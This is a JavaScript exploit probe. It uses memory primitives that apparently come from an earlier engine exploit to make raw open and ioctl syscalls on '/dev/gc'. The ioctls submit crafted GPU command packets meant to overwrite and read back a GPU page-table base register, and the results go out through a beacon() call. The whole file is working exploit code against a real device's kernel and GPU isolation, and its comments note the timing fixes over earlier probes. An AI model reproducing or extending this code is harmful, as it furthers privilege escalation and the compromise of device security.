// probe296 — one-boot milestone: validate SET_CONFIG_REG, then program vmid1
// PT base and read it back. Close is placed one round after each frame (the
// async race that broke probe294).
// R0 open
// R1 [SET 0x226e=0x12345678][read]        -> read1 should be 0x12345678
// R2 close
// R3 [SET 0x28ed=0x64de0005][read]        -> spacing/no-op
// R4 close
// R5 [COPY 0x28ed -> 0x226e][read]        -> read2 should be 0x64de0005
globalThis.POC_ROUNDS = 6;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, FS1 = 0, FS2 = 0, FC = 0, ro = 0, C = 0, fd = -1;
let r = [-2, -2, -2, -2], v = [-1, -1, -1], e = -9;
function base(F) {
  for (let i = 0; i < 72; i++) write8(F + i, 0);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x3c, 0); write32(F + 0x1c, 0); write32(F + 0, 0); write32(F + 0x44, 0);
}
function setframe(F, off, val) {
  base(F);
  write32(F + 0x04, 0xc0016800); // SET_CONFIG_REG (n = 3-2 = 1)
  write32(F + 0x08, off);
  write32(F + 0x0c, val);
  write32(F + 0x10, 0xc0031000); // NOP count3 absorbs forced idx10
}
function copyframe(F, src) {
  base(F);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); // COPY_DATA 6dw
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, src);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  ro = malloc(16); FS1 = malloc(72); FS2 = malloc(72); FC = malloc(72); C = malloc(8);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  setframe(FS1, 0x0000026e, 0x12345678); // 0x226e
  setframe(FS2, 0x000008ed, 0x64de0005); // 0x28ed
  copyframe(FC, 0x000028ed);
  globalThis.PROBE_OUTPUTS = [];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, FS1], tag: 'set1' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read1' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 2 || R === 4) return [{ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' + R }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 3) return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, FS2], tag: 'set2' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read2' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, FC], tag: 'copy' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read3' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const pv = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = pv[1] === null ? -1 : Number(BigInt.asIntN(64, pv[1])); return false; }
  r[R] = pv[1] === null ? -2 : Number(BigInt.asIntN(64, pv[1]));
  if (R === 1 || R === 3 || R === 5) {
    const k = (R - 1) / 2; // 0,1,2
    v[k] = Number((u64(ro) >> 8n) & 0xffffffffn);
    try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, pv[3])), 4, 'e'), 0); } catch (x) { e = -3; }
  } else {
    try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, pv[2])), 4, 'e'), 0); } catch (x) { e = -3; }
  }
  return R + 1 >= 6;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P296', `fd=${fd}|set1=${r[1]}|read1=${h(v[0])}|close1=${r[2]}|set2=${r[3]}|close2=${r[4]}|copy=${r[5]}|pt=${h(v[2])}|e${e}`);
}
